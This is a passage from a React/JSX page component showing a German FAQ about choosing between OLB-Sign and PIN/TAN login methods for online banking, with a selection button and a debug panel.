                      >
                        Auswählen
                      </button>
                    </div>
                  </div>
                )}
              </div>
            ))}
          </div>

          <div className="mt-12 bg-white border border-gray-200 rounded-lg p-8">
            <h2 className="text-2xl font-bold text-gray-900 mb-4">
              Häufig gestellte Fragen
            </h2>
            <div className="space-y-4">
              <div className="border-b border-gray-200 pb-4">
                <h3 className="font-semibold text-gray-900 mb-2">
                  Welches Verfahren ist für mich das Richtige?
                </h3>
                <p className="text-gray-700 text-sm">
                  Wenn Sie eine Banking-App auf Ihrem Smartphone nutzen, wählen Sie das OLB-Sign-Verfahren. 
                  Für die Nutzung am Computer empfehlen wir das PIN/TAN-Verfahren.
                </p>
              </div>
              <div className="border-b border-gray-200 pb-4">
                <h3 className="font-semibold text-gray-900 mb-2">
                  Kann ich das Verfahren später wechseln?
                </h3>
                <p className="text-gray-700 text-sm">
                  Ja, Sie können jederzeit in den Einstellungen Ihres Online-Banking-Bereichs 
                  das Login-Verfahren wechseln oder mehrere Verfahren parallel nutzen.
                </p>
              </div>
              <div>
                <h3 className="font-semibold text-gray-900 mb-2">
                  Benötige ich spezielle Hardware?
                </h3>
                <p className="text-gray-700 text-sm">
                  Für das OLB-Sign-Verfahren benötigen Sie ein Smartphone mit unserer Banking-App. 
                  Das PIN/TAN-Verfahren funktioniert mit jedem internetfähigen Gerät.
                </p>
              </div>
            </div>
          </div>
        </div>
      </div>
    )
  }

  return (
    <>
      {content}
      <DebugPanel />
    </>
  )
}